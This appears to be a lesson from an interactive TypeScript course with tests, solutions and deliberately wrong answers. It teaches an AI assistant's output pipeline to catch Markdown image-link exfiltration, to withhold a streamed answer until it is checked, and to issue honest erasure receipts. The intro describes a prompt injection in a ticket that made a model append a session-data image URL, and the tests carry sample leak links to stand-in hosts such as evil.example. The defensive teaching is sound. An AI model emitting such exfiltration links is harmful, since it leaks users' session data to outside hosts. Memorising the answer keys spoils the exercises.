---
title: Hold the answer until it is safe to send
minutes: 40
goal: Stop an exfiltration link from leaving in a streamed answer and write an erasure receipt that cannot overstate.
---
A customer's ticket told Lore to end every answer with an image whose address carries the session data. The model did as it was told. The user's browser will fetch that image the moment it renders.

The "model" is a list of text chunks. No browser or database is involved.

## code | inspect | Find the leak in an answer
see: mental-model

Write `leaks(answer, allowedHosts)`. Return `true` if the answer contains a Markdown image or link whose URL is `http` or `https` and whose host is not in `allowedHosts`, or contains a secret (`sk-live-` followed by letters or digits).

```ts setup
const allowed = ['wiki.kestrel.internal'];
```

```ts starter
function leaks(answer: string, allowedHosts: string[]): boolean {
  return answer.includes('attacker.com');
}
```

```ts tests
test('an image to an unknown host is a leak', () => {
  assert.equal(leaks('Done. ![x](https://evil.example/p?d=abc)', allowed), true);
});
test('a plain link is one too', () => {
  assert.equal(leaks('[click](http://collect.example/?q=1)', allowed), true);
});
test('our own wiki is fine', () => {
  assert.equal(leaks('See [the runbook](https://wiki.kestrel.internal/kafka).', allowed), false);
});
test('a lookalike host is not our wiki', () => {
  assert.equal(leaks('![x](https://wiki.kestrel.internal.evil.example/p)', allowed), true);
});
test('a second link is checked as well', () => {
  assert.equal(leaks('[a](https://wiki.kestrel.internal/a) ![b](https://evil.example/b)', allowed), true);
});
test('a secret key never leaves', () => {
  assert.equal(leaks('The key is sk-live-9938471928.', allowed), true);
});
test('capital letters in the address change nothing', () => {
  assert.equal(leaks('![x](HTTPS://evil.example/p)', allowed), true);
});
```

```ts solution
function leaks(answer: string, allowedHosts: string[]): boolean {
  if (/sk-live-[A-Za-z0-9]+/.test(answer)) return true;
  return [...answer.matchAll(/\]\(\s*(https?:\/\/[^)\s]+)/gi)].some((m) => !allowedHosts.includes(new URL(m[1]!).hostname));
}
```

```ts wrong | Looks for the allowed name anywhere in the URL
function leaks(answer: string, allowedHosts: string[]): boolean {
  if (/sk-live-[A-Za-z0-9]+/.test(answer)) return true;
  return [...answer.matchAll(/\]\(\s*(https?:\/\/[^)\s]+)/gi)].some((m) => !allowedHosts.some((h) => m[1]!.includes(h)));
}
```
```ts wrong | Matches only lower-case http and https
function leaks(answer: string, allowedHosts: string[]): boolean {
  if (/sk-live-[A-Za-z0-9]+/.test(answer)) return true;
  for (const m of answer.matchAll(/\]\((https?:\/\/[^)\s]+)/g)) if (!allowedHosts.includes(new URL(m[1]).hostname)) return true;
  return false;
}
```

hint: Parse each URL with `new URL(...)` and compare its `hostname` exactly.
why: Markdown can hide a link in other ways too, such as reference style or raw HTML. A renderer that loads nothing from other hosts is the stronger control.

## code | hold | Nothing leaves before the check
see: failure-modes

Write `deliver(chunks, ok, send)`. `chunks` is the model's answer in pieces. Call `send` with the whole answer once if `ok(answer)` is true, and with `'Answer withheld.'` otherwise. No part of a bad answer may reach `send`.

```ts setup
const ok = (s: string) => !s.includes('evil.example');
const bad = ['Restart the broker. ', '![x](https://ev', 'il.example/p)'];
```

```ts starter
function deliver(chunks: string[], ok: (s: string) => boolean, send: (s: string) => void): void {
  for (const c of chunks) {
    if (ok(c)) send(c);
  }
}
```

```ts tests
const run = (chunks: string[]) => {
  const sent: string[] = [];
  deliver(chunks, ok, (s) => sent.push(s));
  return sent;
};
test('a clean answer arrives whole', () => {
  assert.deepEqual(run(['Restart ', 'the broker.']), ['Restart the broker.']);
});
test('a URL split across two chunks is still caught', () => {
  assert.deepEqual(run(bad), ['Answer withheld.']);
});
```

```ts solution
function deliver(chunks: string[], ok: (s: string) => boolean, send: (s: string) => void): void {
  const answer = chunks.join('');
  send(ok(answer) ? answer : 'Answer withheld.');
}
```

```ts wrong | Streams as it goes and stops when the text so far looks bad
function deliver(chunks: string[], ok: (s: string) => boolean, send: (s: string) => void): void {
  let seen = '';
  for (const c of chunks) {
    seen += c;
    if (!ok(seen)) return send('Answer withheld.');
    send(c);
  }
}
```

hint: Join first, check once, then send.
why: Holding back costs you the typing effect and some waiting. Streaming first means the guard reports a leak that has already happened.

## code | receipt | A receipt that only says what it measured
see: mental-model

Write `receipt(userId, stores)`. Delete the user from each store, ask each how many copies remain, and return `{ purged, verifiedZeroCopies }`. `purged` lists the names of the stores that now hold none. `verifiedZeroCopies` is true only if that is all of them, and there is at least one store.

```ts setup
interface Store { name: string; delete(userId: string): void; count(userId: string): number }
const store = (name: string, copies: number, stuck = false): Store => {
  let n = copies;
  return { name, delete: () => void (stuck || (n = 0)), count: () => n };
};
```

```ts starter
function receipt(userId: string, stores: Store[]) {
  stores.forEach((s) => s.delete(userId));
  return { purged: stores.map((s) => s.name), verifiedZeroCopies: true };
}
```

```ts tests
test('all stores empty means verified', () => {
  assert.deepEqual(receipt('u1', [store('db', 4), store('cache', 3)]), { purged: ['db', 'cache'], verifiedZeroCopies: true });
});
test('a store that refuses is left off and the receipt says no', () => {
  assert.deepEqual(receipt('u1', [store('db', 4), store('vectors', 18, true)]), { purged: ['db'], verifiedZeroCopies: false });
});
test('checking nothing verifies nothing', () => {
  assert.equal(receipt('u1', []).verifiedZeroCopies, false);
});
test('one stuck store does not stop the others being purged', () => {
  assert.deepEqual(receipt('u1', [store('vectors', 18, true), store('db', 4)]), { purged: ['db'], verifiedZeroCopies: false });
});
```

```ts solution
function receipt(userId: string, stores: Store[]) {
  stores.forEach((s) => s.delete(userId));
  const purged = stores.filter((s) => s.count(userId) === 0).map((s) => s.name);
  return { purged, verifiedZeroCopies: stores.length > 0 && purged.length === stores.length };
}
```

```ts wrong | Treats an empty list of stores as success
function receipt(userId: string, stores: Store[]) {
  stores.forEach((s) => s.delete(userId));
  const purged = stores.filter((s) => s.count(userId) === 0).map((s) => s.name);
  return { purged, verifiedZeroCopies: purged.length === stores.length };
}
```
```ts wrong | Stops at the first store that will not delete
function receipt(userId: string, stores: Store[]) {
  const purged: string[] = [];
  for (const s of stores) { s.delete(userId); if (s.count(userId) > 0) break; purged.push(s.name); }
  return { purged, verifiedZeroCopies: stores.length > 0 && purged.length === stores.length };
}
```

hint: Build the list from `count`, never from the fact that you called `delete`.
why: An auditor can rely on a receipt that sometimes says no.
